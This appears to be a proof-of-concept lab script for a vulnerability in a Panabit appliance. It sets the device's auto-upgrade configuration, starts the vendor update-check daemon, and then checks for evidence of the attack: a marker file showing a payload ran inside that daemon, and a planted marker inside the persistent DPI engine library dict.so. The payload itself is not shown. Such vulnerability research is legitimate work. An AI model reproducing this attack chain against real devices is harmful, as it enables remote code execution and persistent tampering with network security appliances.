# B08-25 PoC B2 - lab command executed inside the emulated Panabit guest (vendor daemons untouched).
# The admin saved the three switches of the "auto upgrade" page once (ajax_sys_news set_*_conf):
# only the DPI (signature DB) online check is ON, auto-upgrade OFF (upgrade=0), notifications OFF.
. /etc/PG.conf
echo "=== [B2] configuration files exactly as ajax_sys_news set_sys_conf / set_dpi_conf / set_app_conf write them ==="
printf 'enable=0\nnotice=0\n' > ${PGETC}/web/system_news_check.conf
printf 'enable=1\nupgrade=0\nnotice=0\n' > ${PGETC}/web/system_dpi_check.conf
printf 'enable=0\nupgrade=0\nnotice=0\n' > ${PGETC}/web/system_app_check.conf
for f in ${PGETC}/web/system_news_check.conf ${PGETC}/web/system_dpi_check.conf ${PGETC}/web/system_app_check.conf; do echo "--- $f"; cat "$f"; done
echo "=== daemon started through the vendor appctrl (ajax_sys_news:83) ==="
/usr/ramdisk/app/webui/appctrl start sys_new_check >/dev/null 2>&1 &
sleep 3
date '+%T'; ps -eo pid,ppid,user,args | grep '[s]ystem_news_check' || echo "(not running)"
rm -f /tmp/poc_cloud_info_rce.txt
echo "[waiting 140 s for the first cycle of the vendor daemon]"; sleep 140
date '+%T'
echo "[daemon after its first cycle]"; ps -eo pid,ppid,user,args | grep '[s]ystem_news_check' || echo "(not running)"
echo "[marker: payload executed inside the vendor daemon]"; cat /tmp/poc_cloud_info_rce.txt 2>&1
echo "[persistent marker on the application partition]"; cat /usr/panabit/poc_cloud_info_rce_persistent.txt 2>&1
echo "[system_dpi.info written by the vendor script]"; cat /usr/ramdisk/tmp/sys_new/system_dpi.info 2>&1
echo "[files kept by the vendor script]"; ls -la /usr/ramdisk/tmp/sys_new/ 2>&1
echo "[upgrade dir after ipe_monitor 'upgrade_sigdb']"; ls -la /usr/ramdisk/upgrade/ 2>&1; cat /usr/ramdisk/tmp/dpiupresult 2>&1
echo "[engine files: vendor dict.so md5 is 2120e5c8a14344aa5a4f82533d9105e3, vendor dpi.so md5 9afca02f8f148da3c19391e495c1836d]"
md5sum /usr/ramdisk/bin/dpi.so /usr/ramdisk/bin/dict.so /usr/panabit/bin/dpi.so /usr/panabit/bin/dict.so
ls -la /usr/panabit/bin/dict.so /usr/panaetc/web/system_dpi_check.conf
echo "[attacker marker inside the persistent /usr/panabit/bin/dict.so]"; grep -a 'B08-25 POC' /usr/panabit/bin/dict.so || echo "(marker not found)"
